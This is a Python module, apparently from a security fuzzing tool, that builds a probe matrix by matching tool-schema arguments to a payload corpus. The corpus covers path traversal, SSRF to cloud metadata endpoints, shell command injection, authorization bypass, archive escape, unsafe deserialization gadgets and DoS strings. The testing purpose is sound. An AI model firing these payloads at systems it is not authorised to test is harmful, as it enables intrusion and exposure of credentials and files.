"""Schema-driven probe matrix and payload corpus.

Breadth is not one hand-picked payload per target: every tool argument should
be exercised against the boundary families relevant to its shape.  This module
turns a tool schema into a concrete matrix of (tool, argument, boundary,
payload, args) probes, using a small deterministic corpus.
"""
from __future__ import annotations

from pathlib import Path

from .util import sha, short, write_json

PAYLOADS: dict[str, list[str]] = {
    "path_traversal": [
        "../../../../etc/passwd",
        "../../../../etc/hostname",
        "/etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd",
        "....//....//....//etc/passwd",
        "..\\..\\..\\windows\\win.ini",
    ],
    "ssrf": [
        "http://127.0.0.1:1/",
        "http://127.0.0.1:80/",
        "http://localhost/",
        "http://[::1]/",
        "http://0.0.0.0/",
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "file:///etc/passwd",
        "gopher://127.0.0.1:6379/_PING",
        "http://198.51.100.1/redirect?to=http://127.0.0.1/",
    ],
    "cmd_injection": [
        "x; id",
        "x && id",
        "x | id",
        "x$(id)",
        "x`id`",
        "x\nid",
        "x' ; id ; echo '",
        "x\"; id; echo \"",
    ],
    "authz_bypass": [
        "admin",
        "root",
        "owner",
        "*",
        "0",
        "-1",
        "victim-resource-id",
        "../tenant/other",
    ],
    "archive_escape": [
        "../../evil.txt",
        "../evil.sh",
        "/tmp/evil",
        "symlink:../../etc/passwd",
    ],
    "deser": [
        "!!python/object/apply:os.system ['id']",
        "rO0ABXNyABFqYXZhLnV0aWwuSGFzaFNldLpEhZWWuLc0AwAAeHB3DAAAABA/QAAAAAAAAXg=",
        "O:8:\"stdClass\":1:{s:1:\"x\";s:2:\"id\";}",
    ],
    "dos": [
        "A" * 65536,
        "B" * 262144,
        "<<<unique-key>>>",
    ],
}

TACTIC_TO_BOUNDARY = {
    "path_traversal": "path_traversal",
    "ssrf": "ssrf",
    "cmd_injection": "cmd_injection",
    "authz_bypass": "authz_bypass",
    "deserialize": "deser",
    "dos": "dos",
}

BOUNDARY_TACTIC = {
    "path_traversal": "path_traversal",
    "archive_escape": "path_traversal",
    "ssrf": "ssrf",
    "cmd_injection": "cmd_injection",
    "authz_bypass": "authz_bypass",
    "deser": "deserialize",
    "dos": "dos",
}

ARG_HINTS = {
    "path_traversal": ("path", "file", "filename", "name", "dir", "directory", "target", "dest", "output"),
    "ssrf": ("url", "uri", "endpoint", "host", "link", "webhook", "callback", "website"),
    "cmd_injection": ("cmd", "command", "host", "name", "query", "path", "file", "domain", "target", "arg", "param"),
    "authz_bypass": ("id", "user", "user_id", "tenant", "tenant_id", "account", "project", "workspace", "owner", "role", "org"),
    "deser": ("data", "payload", "body", "content", "blob", "object", "state"),
    "dos": ("key", "id", "url", "path", "name", "query", "data", "body", "content"),
}


def _props(tool: dict) -> dict:
    return ((tool.get("inputSchema") or tool.get("input_schema") or {}).get("properties") or {})


def _schema(tool: dict) -> dict:
    return tool.get("inputSchema") or tool.get("input_schema") or {}


def _default_value(prop: dict, name: str, idx: int = 0) -> object:
    spec = prop or {}
    if spec.get("enum"):
        return spec["enum"][0]
    typ = spec.get("type")
    if typ == "integer":
        return 1
    if typ == "number":
        return 1.0
    if typ == "boolean":
        return True
    if typ == "array":
        return []
    if typ == "object":
        return {}
    low = (name or "").lower()
    if "path" in low or "file" in low or "dir" in low:
        return f"/tmp/wraith-probe-{idx}"
    if "url" in low or "uri" in low or "endpoint" in low:
        return "http://127.0.0.1:1/"
    return "x"


def _fill_args(tool: dict, payload: str, arg: str) -> dict:
    schema = _schema(tool)
    props = _props(tool)
    args: dict = {}
    for k, spec in props.items():
        if k == arg:
            args[k] = payload
        else:
            args[k] = _default_value(spec if isinstance(spec, dict) else {}, k)
    for req in schema.get("required") or []:
        if req not in args:
            args[req] = _default_value(props.get(req) or {}, req)
    if arg not in args:
        args[arg] = payload
    return args


def _candidate_args(tool: dict, boundary: str) -> list[str]:
    props = _props(tool)
    if not props:
        return ["input"]
    hints = ARG_HINTS.get(boundary, ())
    scored = []
    for name, spec in props.items():
        low = name.lower()
        score = 2 if any(h in low for h in hints) else 0
        typ = (spec or {}).get("type") if isinstance(spec, dict) else None
        if typ in (None, "string"):
            score += 1
        scored.append((score, name))
    scored.sort(key=lambda x: (-x[0], x[1]))
    return [n for _, n in scored[:4]]


def probe_matrix(tools: list[dict], boundaries: list[str] | None = None,
                 max_probes: int = 600) -> dict:
    """Build a deterministic probe matrix from the server's tool schemas."""
    boundary_list = boundaries or list(PAYLOADS.keys())
    probes: list[dict] = []
    for tool in tools or []:
        name = tool.get("name") or ""
        if not name:
            continue
        desc = (tool.get("description") or "").lower()
        for boundary in boundary_list:
            # Schema-level relevance filter: avoid testing a path payload against
            # a tool with no string arguments at all.
            arg_names = _candidate_args(tool, boundary)
            if not _props(tool):
                # no schema: still produce a probe for the conventional key
                arg_names = [ARG_HINTS.get(boundary, ("input",))[0]]
            hints = ARG_HINTS.get(boundary, ())
            tool_relevant = any(h in name.lower() or h in desc for h in hints)
            for arg in arg_names:
                # If the tool has multiple args, probe all string-like args, but
                # keep non-relevant boundary/arg combinations low priority.
                for stub in PAYLOADS.get(boundary, []):
                    payload = stub
                    if "<<<unique-key>>>" in payload:
                        payload = "probe-" + short(sha(f"{name}:{arg}:{boundary}:{len(probes)}"), 10)
                    args = _fill_args(tool, payload, arg)
                    pid = "matrix-" + short(sha(f"{name}|{arg}|{boundary}|{payload}"), 8)
                    probes.append({
                        "probe_id": pid,
                        "tool": name,
                        "arg": arg,
                        "boundary": boundary,
                        "tactic": BOUNDARY_TACTIC.get(boundary, boundary),
                        "payload": payload,
                        "args": args,
                        "relevance": "high" if tool_relevant else "low",
                        "rationale": f"{boundary} probe on {name}.{arg}",
                        "expected": {
                            "path_traversal": "access/write outside the allowed root",
                            "archive_escape": "archive member written outside the extraction root",
                            "ssrf": "callback or private/metadata endpoint fetched by target",
                            "cmd_injection": "shell metacharacters execute outside intended argv",
                            "authz_bypass": "cross-principal action accepted",
                            "deser": "unsafe deserialization effect",
                            "dos": "unbounded resource growth",
                        }.get(boundary, "boundary hit"),
                    })
                    if len(probes) >= max_probes:
                        break
                if len(probes) >= max_probes:
                    break
            if len(probes) >= max_probes:
                break
        if len(probes) >= max_probes:
            break
    by_boundary: dict[str, int] = {}
    by_tool: dict[str, int] = {}
    for p in probes:
        by_boundary[p["boundary"]] = by_boundary.get(p["boundary"], 0) + 1
        by_tool[p["tool"]] = by_tool.get(p["tool"], 0) + 1
    return {
        "summary": {
            "tools": len({p["tool"] for p in probes}),
            "probes": len(probes),
            "by_boundary": by_boundary,
            "by_tool": by_tool,
            "boundaries": boundary_list,
        },
        "probes": probes,
    }


def select_probes(probes: list[dict], limit: int = 24) -> list[dict]:
    """Pick a bounded, round-robin subset across (tool, boundary) groups.

    High-relevance and first-payload probes get preference, but every tool x
    boundary group is represented before extra payloads or arguments.
    """
    if limit <= 0:
        return []
    buckets: dict[tuple, list[dict]] = {}
    order: list[tuple] = []
    for p in probes:
        key = (p.get("tool"), p.get("boundary"))
        if key not in buckets:
            buckets[key] = []
            order.append(key)
        buckets[key].append(p)
    for key in order:
        buckets[key].sort(key=lambda x: (
            0 if x.get("relevance") == "high" else 1,
            x.get("probe_id") or ""))
    out: list[dict] = []
    idx = 0
    while len(out) < limit:
        progressed = False
        for key in order:
            if idx < len(buckets[key]):
                out.append(buckets[key][idx])
                progressed = True
                if len(out) >= limit:
                    break
        if not progressed:
            break
        idx += 1
    return out


def write_matrix(run_dir: Path, tools: list[dict], boundaries: list[str] | None = None) -> dict:
    out = probe_matrix(tools, boundaries)
    write_json(Path(run_dir) / "matrix.json", out)
    return out
